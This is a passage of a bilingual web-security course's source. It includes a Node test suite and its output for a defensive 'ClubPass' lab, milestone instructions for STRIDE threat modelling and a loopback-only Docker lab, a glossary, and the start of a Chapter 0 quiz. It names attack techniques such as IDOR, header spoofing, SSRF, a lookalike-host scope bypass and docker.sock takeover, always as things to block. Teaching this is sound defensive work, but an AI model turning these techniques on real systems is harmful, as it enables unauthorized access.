    assert.equal(validCheckin.status, 200);
    const logs = app.getAuditLogs();
    assert.equal(logs.length, 1);
    assert.equal(logs[0].actorId, 'staff-hoa');
    assert.equal(logs[0].action, 'CHECKIN_PASS');
    assert.equal(logs[0].targetId, 'P-101');
  });

  it('10. [D] Per-actor rate limit triggers 429 even when caller spoofs a new x-client-ip each call', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 3 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');

    const statuses = [];
    for (let i = 1; i &lt;= 4; i++) {
      const res = await app.handleRequest(
        new Request('http://127.0.0.1:18503/api/passes/P-101', {
          headers: {
            authorization: &#96;Bearer &#36;{anTok}&#96;,
            'x-client-ip': &#96;203.0.113.&#36;{i}&#96;,
          },
        })
      );
      statuses.push(res.status);
    }
    assert.deepEqual(statuses, [200, 200, 200, 429]);
  });
});</code></pre>

<div class="out">▶ Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric)
  ✔ 1. Audits Docker lab specs: catches all 6 isolation mistakes (incl. mount allowlist) and passes hardened config (1.119459ms)
  ✔ 2. Scope guard parses with new URL(): blocks lookalike hosts, non-HTTP, and disallowed ports (0.3395ms)
  ✔ 3. Public config uses strict allowlist and never ships server secrets to the browser (0.386959ms)
  ✔ 4. Constant-time webhook verification handles wrong values, wrong lengths, and non-strings safely (0.089375ms)
  ✔ 5. OAuth merge requires verified matching IdP email and wipes untrusted password on unverified account (0.132625ms)
  ✔ 6. STRIDE threat model engine catches all 6 missing control categories on unhardened routes (0.126875ms)
  ✔ 7. STRIDE threat model engine reports 0 findings once all baseline controls are present (0.072ms)
  ✔ 8. [S] &amp; [I] Blocks spoofed headers/forged tokens (401) and IDOR reads (403) while allowing owner (12.32675ms)
  ✔ 9. [E], [T], [R] Blocks student checkin (403) &amp; extra fields (400), logs valid staff checkin (1.588958ms)
  ✔ 10. [D] Per-actor rate limit triggers 429 even when caller spoofs a new x-client-ip each call (0.559083ms)
✔ Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric) (17.549417ms)
ℹ tests 10
ℹ suites 1
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 81.491625</div>

<h3>🚀 Thử thách thêm (cho người muốn đi xa hơn)</h3>
<ul>
  <li><strong>Thử thách 1 — Bổ sung thu hồi phiên (<code>roleVersion</code>) cho ClubPass:</strong> mô phỏng đúng bản sửa của sự cố dự án sinh viên ngày 15/11/2026 (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu 1/2</a>): gắn thêm số nguyên <code>roleVersion</code> vào <code>signClubPassToken</code>, lưu phiên bản hiện tại của từng user trong <code>Map</code>, từ chối token cũ bằng <code>401 SESSION_REVOKED</code> sau khi đổi mật khẩu hoặc hạ vai trò, rồi viết Test #11 chứng minh token cũ chết ngay lập tức.</li>
  <li><strong>Thử thách 2 — Cho phép IPv6 loopback <code>[::1]</code>, bắt cú pháp dài (long syntax), <code>network_mode: host</code> và đọc thẳng <code>docker-compose.yml</code>:</strong> để ý rằng cách tách <code>split(':')</code> cơ bản trong <code>auditDockerLabSpecSafe</code> đã chặn sẵn <code>0.0.0.0:3000:3000</code> lẫn <code>[::]:3000:3000</code>, nhưng lại <em>báo oan</em> địa chỉ IPv6 vòng lặp hợp lệ <code>[::1]:3000:3000</code> vì dấu <code>:</code> bên trong <code>[::1]</code> làm gãy phép tách chuỗi. Hãy nâng cấp <code>auditDockerLabSpecSafe</code> để: (a) phân tích đúng IPv6 có ngoặc vuông để cho phép <code>[::1]:3000:3000</code> trong khi vẫn chặn cổng không chỉ rõ host (<code>"3000"</code>, <code>"3000:3000"</code>) và địa chỉ mở (<code>0.0.0.0</code>, <code>[::]</code>); (b) kiểm tra cú pháp dài (<strong>long syntax</strong>) dạng đối tượng của Compose (<code>{ target: 3000, published: 3000, host_ip: '127.0.0.1' }</code>, báo lỗi khi thiếu hoặc <code>host_ip</code> khác loopback) và chặn <code>network_mode: 'host'</code>; và (c) viết thêm hàm đọc tệp <code>docker-compose.yml</code> thật để cảnh báo trước khi chạy <code>docker compose up</code>.</li>
  <li><strong>Thử thách 3 — Chuyển chế độ chặn IDOR sang <code>404</code> chống liệt kê:</strong> thêm tuỳ chọn <code>hideUnauthorizedAs404: true</code> vào <code>createClubPassAppSafe</code> sao cho khi đọc trộm <code>GET /api/passes/:id</code> hệ thống trả đúng thông báo <code>404 NOT_FOUND</code> giống hệt vé không tồn tại, ngăn kẻ xấu dò danh sách mã vé.</li>
</ul>

<h3>🛠 Mốc dự án 0 — Chốt đề tài chính thức, Dựng phòng lab an toàn &amp; Viết mô hình STRIDE 20 phút</h3>
<p>Đây là điểm xuất phát chính thức của <strong>dự án bảo mật xuyên suốt khoá học</strong>! Ở bài <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, bạn đã xem trước 6 đề tài gợi ý (kèm ô tự chọn). Ở <strong>Mốc dự án 0</strong> này, bạn sẽ chốt đề tài, khởi tạo kho Git sạch bí mật, dựng phòng lab Docker cục bộ gắn <code>127.0.0.1</code> và viết tài liệu mô hình hoá mối đe doạ STRIDE đầu tiên — tạo nền móng để các Chương 1 đến Chương 11 lần lượt tăng cứng qua từng mốc.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Kho Git &amp; Chốt đề tài</span><span class="lz-v">Khởi tạo kho Git có <code>.gitignore</code> chặn <code>.env*</code>, <code>*.pem</code>, <code>*.key</code>; ghi rõ trong <code>README.md</code> đề tài đã chọn, tối thiểu 2 vai trò người dùng, 1 cơ sở dữ liệu và 1 luồng dữ liệu nhạy cảm.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Phòng lab cục bộ</span><span class="lz-v">Tạo <code>docker-compose.lab.yml</code> chỉ lắng nghe vòng lặp nội bộ (mọi cổng gắn <code>127.0.0.1</code>, <code>cap_drop: [ALL]</code>, <code>no-new-privileges:true</code>, giới hạn RAM/PID, chỉ dùng dữ liệu giả lập) — xem thêm <a href="/courses/docker">khoá Docker</a> nếu muốn đào sâu Compose.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Tài liệu STRIDE 20 phút</span><span class="lz-v">Viết <code>docs/milestone-0-threat-model.md</code> trả lời đủ 4 câu hỏi của Adam Shostack: ≥ 4 Tài sản (Assets), ≥ 3 Nhóm kẻ tấn công (Threat Actors), bảng Bề mặt tấn công / Ranh giới tin cậy theo từng route và bảng 6 dòng STRIDE kèm hướng xử lý META (đọc thêm ở <a href="/courses/threat-modeling">khoá Threat Modeling</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Test bảo mật nền</span><span class="lz-v">Commit tối thiểu 2 bài test tự động (<code>node --test</code>, Vitest hoặc JUnit — xem thêm <a href="/courses/testing">khoá Testing</a>) kiểm chứng cấu hình công khai không lộ bí mật và script test từ chối URL ngoài phạm vi <code>127.0.0.1</code>.</span></div>
</div>

<h4>Mốc dự án 0 nghĩa là gì với từng đề tài gợi ý</h4>
<table>
  <thead>
    <tr><th>#</th><th>Đề tài dự án xuyên suốt</th><th>Tài sản trọng yếu &amp; trọng tâm STRIDE đầu tiên cho <code>docs/milestone-0-threat-model.md</code></th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — API đặt phòng lab &amp; mượn thiết bị trường học</strong></td><td>Tài sản: hồ sơ đặt phòng, trạng thái duyệt của giảng viên, khoá ký phiên, danh mục thiết bị. Mối đe doạ hàng đầu: sinh viên giả vai giảng viên (<code>[S][E]</code>), đọc trộm đơn đặt của bạn khác (<code>[I]</code>), gửi kèm <code>status: APPROVED</code> (<code>[T]</code>).</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Web bán khoá học mini &amp; cổng nộp bài tập</strong></td><td>Tài sản: quyền truy cập bài giảng trả phí, bài nộp sinh viên, tính toàn vẹn điểm số, khoá webhook thanh toán. Mối đe doạ: đọc bài trả phí chưa mua (<code>[I]</code>), giả mạo webhook thanh toán (<code>[S][T]</code>), spam nộp tệp làm đầy ổ (<code>[D]</code>).</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Ví điểm thưởng &amp; thanh toán nội bộ thử nghiệm</strong></td><td>Tài sản: số dư điểm sinh viên, sổ cái giao dịch, khoá ký webhook, nhật ký chỉnh điểm admin. Mối đe doạ: chuyển số điểm âm hoặc sửa giá (<code>[T]</code>), phát lại/chối bỏ giao dịch (<code>[R]</code>), đọc trộm số dư người khác (<code>[I]</code>).</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Mạng xã hội hỏi-đáp &amp; chia sẻ ghi chú Markdown</strong></td><td>Tài sản: tài khoản/phiên người dùng, bản nháp riêng tư, luật chặn người dùng, quyền kiểm duyệt viên. Mối đe doạ: đánh cắp cookie phiên qua ghi chú (<code>[T][I]</code>), lộ trạng thái tới người bị chặn (<code>[I]</code>), dò mật khẩu hàng loạt (<code>[S][D]</code>).</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Cổng đặt lịch khám &amp; hồ sơ phòng khám nhỏ</strong></td><td>Tài sản: ghi chú bệnh án, lịch làm việc bác sĩ, tài khoản nhân viên, nhật ký kiểm toán. Mối đe doạ: IDOR theo mã bệnh nhân (<code>[I]</code>), sửa đơn thuốc không lưu vết (<code>[R]</code>), phiên cũ vẫn sống sau khi đổi mật khẩu (<code>[S]</code>).</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Kho chia sẻ tài liệu &amp; đính kèm cho đồ án nhóm</strong></td><td>Tài sản: tệp đồ án riêng tư, khoá lưu trữ đối tượng (object storage), mã liên kết chia sẻ, hạn mức dung lượng. Mối đe doạ: URL ký sẵn cho tải HTML/SVG hoặc xoá tệp của người khác (<code>[T][E]</code>), SSRF khi nhập link ngoài (<code>[I]</code>), bơm tệp làm tràn bộ nhớ (<code>[D]</code>).</td></tr>
    <tr><td>7</td><td><strong>Ô tự chọn — Đề tài riêng của bạn</strong></td><td>Dùng chính đồ án SWP391 hoặc sản phẩm cá nhân (cần ít nhất 2 vai trò người dùng, 1 CSDL và 1 luồng dữ liệu nhạy cảm); ghi rõ ≥ 4 tài sản, ≥ 3 nhóm kẻ tấn công, bảng ranh giới tin cậy và kế hoạch 6 dòng STRIDE trong <code>docs/milestone-0-threat-model.md</code>.</td></tr>
  </tbody>
</table>

<h4>Đầu ra cần nộp &amp; tiêu chí hoàn thành Mốc dự án 0</h4>
<div class="callout ok">
  <p><strong>🎯 Đạt khi (Mốc dự án 0):</strong></p>
  <ul>
    <li>Kho Git dự án của bạn đã khởi tạo với tag/commit <code>milestone-0-foundation</code>, tệp <code>.gitignore</code> chặn <code>.env*</code> và <code>README.md</code> ghi rõ tên đề tài cùng cam kết đạo đức kiểm thử (chỉ thử trên <code>127.0.0.1</code> / lab của mình).</li>
    <li>Tệp <code>docker-compose.lab.yml</code> (hoặc cấu hình chạy lab cục bộ) đạt trọn 6 luật của <code>auditDockerLabSpecSafe</code> (cổng gắn <code>127.0.0.1</code>, không mount đường dẫn nguy hiểm, không <code>privileged</code>, có <code>cap_drop: [ALL]</code>, <code>no-new-privileges</code> và giới hạn RAM/PID).</li>
    <li>Tệp <code>docs/milestone-0-threat-model.md</code> trả lời đủ 4 câu hỏi mô hình hoá mối đe doạ với ≥ 4 tài sản, ≥ 3 nhóm kẻ tấn công, bảng bề mặt tấn công các route khởi tạo và bảng 6 dòng STRIDE gắn với các chương sắp học.</li>
    <li>Bộ test bảo mật nền chạy trên máy báo <strong>0 lỗi (0 failures)</strong>, và bạn đã dán link đăng ký đề tài dự án bên dưới trước khi sang <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</li>
  </ul>
</div>
<p>Gắn xong tag Mốc dự án 0, hãy làm ngay <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Bài 0.4 — Kiểm tra Chương 0 (8 câu)</a> để chốt phản xạ nền tảng trước khi bước vào <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Chương 1 — Injection</a> (và sau đó là <a href="/courses/web-security/learn?lessonSlug=sec-1-5-lab">Lab 1.5</a>).</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code> trên máy bạn và xác nhận đủ cả 4 phần kết quả lỗi từ <code>[1]</code> tới <code>[4]</code> hiện rõ trên terminal.</li>
    <li>Tạo tệp <code>chay/sec-0-3-lab/my-fix.mjs</code> từ khung sạch, tự viết và <code>export</code> đủ 8 hàm (<code>auditDockerLabSpecSafe</code>, <code>assertSafeLabTargetSafe</code>, <code>buildPublicConfigSafe</code>, <code>verifyInternalWebhookSafe</code>, <code>mergeOAuthAccountSafe</code>, <code>evaluateThreatModelSafe</code>, <code>createClubPassAppSafe</code>, <code>signClubPassToken</code>) trước khi mở xem <code>02-loi-giai-clubpass.mjs</code>.</li>
    <li>Chạy <code>node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code> trên bản mẫu, sau đó đổi dòng 15 trong <code>03-bo-test-cham-diem.mjs</code> sang <code>'./my-fix.mjs'</code> và sửa đến khi chính mã của bạn đạt <code>pass 10, fail 0</code>.</li>
    <li>Thực hiện phép kiểm hồi quy có kiểm soát trong <code>02-loi-giai-clubpass.mjs</code> (hoặc <code>my-fix.mjs</code>): tạm sửa dòng <code>passwordHash: wasVerified ? existingUser.passwordHash : null,</code> bên trong hàm <code>mergeOAuthAccountSafe</code> thành <code>passwordHash: existingUser.passwordHash,</code> rồi chạy lại <code>03-bo-test-cham-diem.mjs</code>. Xác nhận chỉ riêng Test #5 lập tức chuyển <strong>đỏ</strong> (<code>pass 9, fail 1</code>), sau đó khôi phục lại dòng cũ để cả 10 test xanh trở lại.</li>
  </ol>
  <p><strong>Đạt khi:</strong> bạn đã tự chạy thấy đủ 4 phần lỗi ở <code>01-starter-clubpass.mjs</code>, thấy Test #5 bắt trúng lỗi hồi quy gộp OAuth khi sửa dòng <code>passwordHash</code>, và kết thúc với <code>tests 10, pass 10, fail 0</code> trên <code>03-bo-test-cham-diem.mjs</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Loopback binding (Gắn vòng lặp cục bộ)</span><span class="v">Giới hạn dịch vụ hoặc cổng Docker chỉ lắng nghe trên <code>127.0.0.1</code> / <code>[::1]</code> để chỉ máy bạn kết nối được, chặn máy khác trong mạng LAN/Wi-Fi.</span></div>
  <div class="kv"><span class="k">Scope guard (Chốt kiểm phạm vi)</span><span class="v">Hàm phân tích URL bằng <code>new URL()</code> (không dùng <code>startsWith()</code>) để dừng ngay script kiểm thử nếu mục tiêu lệch host, giao thức hoặc cổng được phép.</span></div>
  <div class="kv"><span class="k">Constant-time comparison (So sánh thời gian hằng)</span><span class="v">So sánh hai chuỗi bí mật bằng <code>crypto.timingSafeEqual</code> (sau khi kiểm bằng nhau về độ dài byte) để thời gian phản hồi không làm lộ dần từng ký tự.</span></div>
  <div class="kv"><span class="k">Pre-account hijacking (Chiếm tài khoản trước)</span><span class="v">Kẻ xấu đăng ký trước bằng email nạn nhân (chưa xác thực email) để giữ lại quyền đăng nhập bằng mật khẩu nếu sau này hệ thống gộp OAuth mà quên xoá mật khẩu cũ.</span></div>
  <div class="kv"><span class="k">STRIDE (6 nhóm mối đe doạ)</span><span class="v">Bảng kiểm thiết kế bảo mật 6 chữ: Spoofing (Giả mạo), Tampering (Sửa dữ liệu), Repudiation (Chối bỏ), Information Disclosure (Lộ thông tin), Denial of Service (Từ chối dịch vụ), Elevation of Privilege (Leo thang đặc quyền).</span></div>
  <div class="kv"><span class="k">IDOR (Truy cập trực tiếp đối tượng thiếu kiểm quyền)</span><span class="v">Đọc hoặc sửa dữ liệu của người khác chỉ bằng cách đổi mã ID trên URL khi máy chủ quên kiểm chủ sở hữu.</span></div>
  <div class="kv"><span class="k">Trust boundary (Ranh giới tin cậy)</span><span class="v">Mọi đường ranh nơi dữ liệu đi từ vùng không tin cậy (trình duyệt, app di động, webhook ngoài) sang vùng tin cậy (API hoặc cơ sở dữ liệu của bạn).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Trước khi săn lỗ hổng nâng cao, hãy khoá chặt 4 nền móng Giai đoạn 0: phòng lab cục bộ cách ly, không rò rỉ bí mật, mô hình STRIDE 20 phút sống cùng mã nguồn và xác thực/kiểm quyền chủ sở hữu phía máy chủ.</li>
  <li>Luôn gắn phòng lab Docker cố ý có lỗ vào <code>127.0.0.1</code> kèm <code>--cap-drop=ALL</code>, <code>no-new-privileges</code> và giới hạn RAM/PID, đồng thời kiểm URL mục tiêu bằng <code>new URL()</code> thay vì <code>startsWith()</code>.</li>
  <li>Dùng danh sách trắng cho cấu hình gửi trình duyệt, trường nhận vào ở API lẫn đường dẫn mount Docker, so bí mật nội bộ bằng <code>crypto.timingSafeEqual</code> (kiểm độ dài byte trước), và chỉ tự gộp tài khoản OAuth khi IdP xác nhận <code>emailVerified</code> và email khớp sau chuẩn hoá (kèm xoá <code>passwordHash</code> nếu tài khoản cũ chưa xác thực).</li>
  <li>Chuyển từng phát hiện STRIDE thành chốt chặn chạy thật (token ký HMAC, kiểm chủ sở hữu/vai trò, danh sách trắng trường dữ liệu, nhật ký kiểm toán, giới hạn tần suất theo <code>actor.userId</code>) và khoá chặt bằng test tự động.</li>
  <li>Đăng ký đề tài xuyên suốt và hoàn thành <strong>Mốc dự án 0</strong> giúp bạn có ngay một kho Git kèm bản thiết kế bảo mật thật để tăng cứng dần từ Chương 1 đến Chương 11.</li>
  <li>Bước tiếp theo: làm <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4 (Kiểm tra Chương 0)</a> rồi bước sang <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Chương 1 — SQL Injection</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 Project (Trang chính thức)</span><span class="lc-sub">Cổng tài liệu chính thức cho OWASP Top 10:2025 và 2021 giúp bạn ánh xạ chuẩn xác từng mối đe doạ trong Mốc dự án 0.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Danh sách kiểm tra chính thức về gắn cổng loopback, bỏ quyền nhân Linux, no-new-privileges và tránh mount thư mục máy thật.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Hướng dẫn thực chiến lập danh sách tài sản, ranh giới tin cậy, STRIDE và chuyển rủi ro thành chốt chặn kiểm thử được.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop (Ứng dụng lab chính thức)</span><span class="lc-sub">Ứng dụng web Node.js/Express cố ý có lỗ hổng của OWASP để bạn chạy cục bộ trong Docker trên 127.0.0.1 xuyên suốt khoá học.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 0.4 — Kiểm tra Chương 0 (8 câu)</span><span class="lc-sub">Kiểm tra phản xạ bảo mật Giai đoạn 0 qua 8 tình huống đọc mã, cấu hình Docker và mô hình hoá mối đe doạ trước khi vào Chương 1.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.4 — Chapter 0 quiz|||0.4 — Kiểm tra Chương 0",
      slug: "sec-0-4-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu hỏi tình huống thực tế kiểm tra toàn bộ Chương 0: tư duy bảo mật và OWASP Top 10:2025, xử lý lộ bí mật/gộp OAuth/timingSafeEqual, phòng lab Docker an toàn và đạo đức kiểm thử, cùng mô hình hoá mối đe doạ STRIDE trong 20 phút.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.4 · Quiz</span>
<h2>Check what stuck across Security Mindset, Real Breaches, Safe Labs, and STRIDE</h2>
<p class="lead">Eight practical design-review, incident-response, and lab-safety scenarios covering all of Section 0 (Lessons 0.8, 0.9, 0.1, 0.2, and Lab 0.3). You have 12 minutes — read each scenario like a backend developer reviewing a teammate's sprint ticket before deploy.</p>

<div class="callout ok">
<p><strong>Target score: 7/8 or higher.</strong> None of these questions ask you to recite textbook definitions — every question puts you inside a real student-project or internship (OJT) decision where a "looks-safe" shortcut fails. The four habits that matter most before moving to Chapter 1: never confusing HTTPS, JWT authentication, or hidden React buttons with server-side authorization (0.8), rotating leaked secrets <em>first</em> instead of trusting <code>git rm</code> or shipping keys in <code>NEXT_PUBLIC_*</code> (0.9), isolating local Docker labs on <code>127.0.0.1</code> with <code>new URL()</code> scope checks and strict lab ethics (0.1), and keeping a living 20-minute STRIDE threat model whenever features change (0.2). Remember our non-negotiable ethics rule: only test attack payloads on your own local <code>127.0.0.1</code> lab or authorized targets.</p>
</div>

<h3>Self-check before you start</h3>
<p>Before clicking start, check honestly whether you can explain each of these seven Section 0 habits in your own words:</p>
<ul>
<li>I can explain why HTTPS, a valid JWT (JSON Web Token — a signed login credential proving <em>who</em> called), and hiding a button in React never stop IDOR (Insecure Direct Object Reference — reading or changing someone else's record by swapping an ID), and why server-side ownership checks (returning <code>403</code>, or <code>404</code> when hiding record existence) are mandatory (Lesson 0.8).</li>
<li>I can map OWASP Top 10:2025 accurately against 2021 — especially that <strong>A01:2025 Broken Access Control</strong> stays #1 and now absorbs SSRF (Server-Side Request Forgery, previously A10:2021), <strong>A03:2025</strong> is Software Supply Chain Failures, <strong>A05:2025</strong> is Injection, <strong>A06:2025</strong> is Insecure Design, and <strong>A10:2025</strong> is Mishandling of Exceptional Conditions — and distinguish <em>Vulnerability</em>, <em>Threat</em>, <em>Exploit</em>, and <em>Risk</em> (Lesson 0.8).</li>
<li>I know the exact order of action when <code>.env</code> is pushed to a public GitHub repo (revoke and rotate secrets <em>first</em>, check usage logs, then scrub Git history and enable secret scanning — never relying on <code>git rm</code> alone) and why third-party API keys must live on the server behind a backend proxy rather than in <code>NEXT_PUBLIC_*</code> frontend variables (Lesson 0.9).</li>
<li>I can diagnose two subtle backend bugs caught in a real student production codebase: OAuth pre-account hijacking (clearing <code>password</code> to <code>null</code> and revoking all existing sessions and refresh tokens when merging OAuth into an unverified email account) and timing side-channels from comparing secrets with <code>===</code> instead of hashing both sides with SHA-256 (or HMAC) and calling <code>crypto.timingSafeEqual</code> (Node.js) or <code>MessageDigest.isEqual</code> (Java) on equal-length digests (checking byte length early avoids <code>RangeError</code> and hides content, though it still reveals secret length) (Lesson 0.9 &amp; Lab 0.3).</li>
<li>I can launch OWASP Juice Shop safely on my own laptop using <code>-p 127.0.0.1:3000:3000 --rm --cap-drop=ALL --security-opt=no-new-privileges --memory=512m --pids-limit=256</code> with zero host mounts, and explain why traffic to a published port like <code>-p 3000:3000</code> is DNAT'd at <code>PREROUTING</code> and routed through <code>FORWARD</code> (<code>DOCKER-USER</code> → <code>DOCKER</code>), never entering <code>INPUT</code> so <code>ufw deny 3000</code> never touches it (requiring rules in <code>DOCKER-USER</code> or binding to <code>127.0.0.1</code>), and why <code>--privileged</code> or mounting <code>/var/run/docker.sock</code> allows host takeover (Lesson 0.1).</li>
<li>I can explain why checking a lab target URL with <code>startsWith('http://127.0.0.1')</code> fails against <code>http://127.0.0.1.evil.example:3000/</code>, why parsing with <code>new URL()</code> (verifying <code>protocol</code>, forbidding <code>username</code>/<code>password</code>, exact-matching loopback <code>hostname</code>, and allowlisting lab ports) fixes it, and why probing any live website without written authorization is unacceptable even if no data is taken (Lesson 0.1).</li>
<li>I can run a 20-minute threat model using Adam Shostack's 4 questions (What are we working on? What can go wrong? What are we going to do about it? Did we do a good enough job?), apply all six STRIDE categories (Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege) across trust boundaries, and update the model whenever new features or cross-feature interactions land (Lesson 0.2).</li>
</ul>

<h3>Section 0 mental map in 30 seconds</h3>
<p><strong>Everyday analogy:</strong> think of building a campus building safely before opening day. You do not wait until after concrete dries to ask where the locks go — you walk the blueprint first (<strong>Lesson 0.2 STRIDE</strong>), run risky material tests inside a sealed chemistry fume hood instead of the public hallway (<strong>Lesson 0.1 Docker lab</strong>), never print the vault combination on public flyers or leave a stranger's spare key on a locker (<strong>Lesson 0.9 secrets &amp; OAuth hygiene</strong>), and put an actual guard at the back door instead of merely painting over the doorknob on the front map (<strong>Lesson 0.8 server-side authorization</strong>).</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">0.8 · Mindset</span>
    <span class="lz-t">Own the server boundary</span>
    <span class="lz-d">HTTPS, JWT login, and hidden UI buttons never replace server-side ownership checks. Know OWASP Top 10:2025, the CIA triad (Confidentiality – Integrity – Availability), and Vulnerability vs. Exploit.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.9 · Real bugs</span>
    <span class="lz-t">Protect secrets &amp; auth flows</span>
    <span class="lz-d">Rotate leaked keys first (never trust <code>git rm</code>), keep third-party keys behind a backend proxy, clear old passwords and revoke sessions on unverified OAuth merges, and hash + compare with <code>timingSafeEqual</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.1 · Safe lab</span>
    <span class="lz-t">Isolate &amp; stay legal</span>
    <span class="lz-d">Bind labs strictly to <code>127.0.0.1</code> (published ports take <code>FORWARD</code>, skipping UFW <code>INPUT</code>), drop capabilities, never mount <code>docker.sock</code>, parse URLs with <code>new URL()</code>, and test only authorized targets.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.2 · STRIDE</span>
    <span class="lz-t">Model before coding</span>
    <span class="lz-d">Answer Shostack's 4 questions in 20 minutes, inspect cross-feature trust boundaries with S–T–R–I–D–E, key rate limits by verified <code>actor.userId</code>, and lock controls with tests.</span>
  </div>
</div>

<p>Before moving from Section 0 into Chapter 1 (Injection), picture how all four foundational gates from Lab 0.3 stack together to protect every project you build:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Gate 1 · Safe lab</span>
    <span class="lz-v">Loopback-only container binding (<code>127.0.0.1</code>), dropped Linux capabilities, no host mounts, fake data only, and <code>new URL()</code> scope enforcement.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Gate 2 · Secret &amp; auth hygiene</span>
    <span class="lz-v">Explicit public-config allowlists, backend proxy for third-party API keys, constant-time secret comparison (hashing both sides before <code>timingSafeEqual</code>), and clean unverified OAuth merges (clearing passwords and revoking sessions/tokens).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Gate 3 · Living STRIDE design</span>
    <span class="lz-v">Map assets, threat actors, attack surface, and trust boundaries before each sprint — especially where two features interact — to prevent A06:2025 Insecure Design.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Gate 4 · Server checks &amp; CI tests</span>
    <span class="lz-v">Verify signed tokens, ownership/roles, input allowlists, audit logs, and authenticated rate limits on the server, locked permanently with automated regression tests.</span>
  </div>
</div>

<h3>At work: a real sprint kickoff &amp; design review</h3>
<p>Picture a sprint planning session during your OJT internship: a teammate proposes adding a quick "Import profile avatar from URL + Export team invoice" feature and wants to spin up a test clone of the app on a shared VPS to try out payloads. Before anyone writes a single route, a senior engineer pauses the ticket with three Section 0 checkpoints:</p>
<ul>
<li><strong>Lab isolation &amp; ethics (0.1):</strong> <em>"Never put a deliberately weakened or debug test app on a public VPS — run it locally in Docker bound to <code>127.0.0.1</code> with <code>--cap-drop=ALL</code> and synthetic data only, and never run test payloads against any live server outside written scope."</em></li>
<li><strong>Secrets &amp; config boundary (0.9):</strong> <em>"Keep the invoice-generator API key out of <code>NEXT_PUBLIC_*</code> and out of Git; proxy it through the backend with runtime env vars, and compare any internal webhook secret by hashing both sides with SHA-256 (or HMAC) and calling <code>crypto.timingSafeEqual</code> on the equal-length digests instead of <code>===</code>."</em></li>
<li><strong>20-minute STRIDE update (0.2 &amp; 0.8):</strong> <em>"Add this URL-import and invoice-export flow to our living threat model right now: prevent SSRF (A01:2025 — the main lesson from Capital One 2019) on the avatar URL by allowlisting hosts, resolving DNS and blocking loopback/link-local/private IPs (<code>169.254.0.0/16</code>), disabling auto-redirects, and enforcing IMDSv2 on EC2 (hop limit 1); verify invoice ownership on the server (not just hiding the button in React), log every export to <code>audit_logs</code> (R), and rate-limit by verified <code>actor.userId</code> rather than a client IP header (D)."</em></li>
</ul>

<h3>What interviewers will ask</h3>
<p>These three Section 0 questions come up regularly in OJT and junior backend interviews — practice delivering the concise core answer first:</p>
<ul>
<li><strong>"We already have HTTPS, JWT login, and hidden admin buttons on React — what can still go wrong?"</strong> — HTTPS only protects data in transit, JWT proves identity (not record ownership), and UI hiding is trivial to bypass via <code>curl</code>; without server-side ownership and role checks, the API stays wide open to IDOR / Broken Access Control (A01:2025).</li>
